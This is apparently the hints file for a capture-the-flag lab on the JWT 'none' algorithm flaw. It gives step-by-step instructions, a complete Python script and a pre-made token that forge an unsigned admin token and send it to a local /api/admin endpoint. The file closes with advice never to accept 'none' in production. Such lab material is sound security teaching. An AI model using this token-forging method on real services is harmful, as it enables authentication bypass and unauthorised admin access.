# Token Time Travel - Hints

Progressive hints for when you're stuck. Try to solve as much as you can before checking these!

## Hint 1: Understanding JWT Structure
JWT (JSON Web Tokens) consist of three parts separated by dots:
- **Header**: Contains metadata like algorithm type
- **Payload**: Contains claims (user data)
- **Signature**: Cryptographic signature to verify authenticity

Format: `header.payload.signature`

Each part is Base64URL encoded. You can decode them at https://jwt.io

## Hint 2: What Needs to Change?
Look at your token's payload. You'll see:
```json
{
  "username": "your_username",
  "role": "user",
  ...
}
```

The server checks TWO things:
1. Is the role "admin"?
2. Is the username "admin"?

Both need to be "admin" to get the flag!

## Hint 3: The Problem with Signatures
If you try to just modify the payload and re-encode it, the signature won't match anymore. The server will reject your token.

But what if there was a way to bypass signature verification entirely?

Research: "JWT none algorithm vulnerability"

## Hint 4: The "none" Algorithm Attack
Some JWT libraries accept a special algorithm called "none" which means "no signature required"!

If you change the header's "alg" field from "HS256" to "none", the server might accept your token without checking the signature!

Look at the accepted algorithms in the app code or test it out.

## Hint 5: Step-by-Step Modification
Here's exactly what you need to do:

1. **Decode your token** at jwt.io or using Python:
   ```python
   import base64, json
   parts = token.split('.')
   header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
   payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
   ```

2. **Modify the header**:
   ```json
   {
     "alg": "none",
     "typ": "JWT"
   }
   ```

3. **Modify the payload**:
   ```json
   {
     "username": "admin",
     "role": "admin",
     "iat": <keep original>,
     "exp": <keep original or use far future>,
     "nbf": <keep original>
   }
   ```

4. **Encode both parts** (Base64URL without padding):
   ```python
   import base64, json
   
   header_b64 = base64.urlsafe_b64encode(
       json.dumps(new_header, separators=(',', ':')).encode()
   ).rstrip(b'=').decode()
   
   payload_b64 = base64.urlsafe_b64encode(
       json.dumps(new_payload, separators=(',', ':')).encode()
   ).rstrip(b'=').decode()
   ```

5. **Create the new token** (note the trailing dot!):
   ```python
   new_token = f"{header_b64}.{payload_b64}."
   ```

6. **Submit to /api/admin** with Authorization header:
   ```
   Authorization: Bearer <new_token>
   ```

## Hint 6: Complete Solution
Still stuck? Here's a complete Python script:

```python
import base64
import json
import requests

# Your original token from login
original_token = "YOUR_TOKEN_HERE"

# New header with "none" algorithm
new_header = {
    "alg": "none",
    "typ": "JWT"
}

# New payload with admin privileges
new_payload = {
    "username": "admin",
    "role": "admin",
    "iat": 1698011000,
    "exp": 9999999999,  # Far future
    "nbf": 1698011000
}

# Encode header
header_encoded = base64.urlsafe_b64encode(
    json.dumps(new_header, separators=(',', ':')).encode()
).rstrip(b'=').decode()

# Encode payload  
payload_encoded = base64.urlsafe_b64encode(
    json.dumps(new_payload, separators=(',', ':')).encode()
).rstrip(b'=').decode()

# Create new token (no signature, but keep trailing dot!)
new_token = f"{header_encoded}.{payload_encoded}."

print(f"New token: {new_token}")

# Get the flag
response = requests.get(
    "http://localhost:8088/api/admin",
    headers={"Authorization": f"Bearer {new_token}"}
)

print(response.json())
```

Or use this pre-made token (might work if timestamps are valid):
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNjk4MDExMDAwLCJleHAiOjk5OTk5OTk5OTksIm5iZiI6MTY5ODAxMTAwMH0.
```

## Alternative Method: Using jwt.io

1. Go to https://jwt.io
2. Paste your token in the "Encoded" section
3. In the "Decoded" section:
   - Header: Change `"alg": "HS256"` to `"alg": "none"`
   - Payload: Change `"role": "user"` to `"role": "admin"`
   - Payload: Change `"username": "yourname"` to `"username": "admin"`
4. The signature section will turn red (that's okay!)
5. Copy the encoded token
6. Add a trailing dot if missing: `token.`
7. Use it in the Authorization header

## Key Concepts to Remember

- **JWT Structure**: header.payload.signature
- **Base64URL**: Like Base64 but uses `-` and `_` instead of `+` and `/`
- **"none" Algorithm**: Bypasses signature verification
- **Trailing Dot**: Required when using "none" algorithm
- **Both Checks**: Must be username="admin" AND role="admin"

## Why This Works

The server's JWT verification accepts "none" as a valid algorithm. When it sees this algorithm in the token header, it skips signature verification. This allows you to create a token with any claims you want!

In production, NEVER accept the "none" algorithm. Always use a whitelist of secure algorithms like HS256, RS256, etc.

Good luck! 🚀
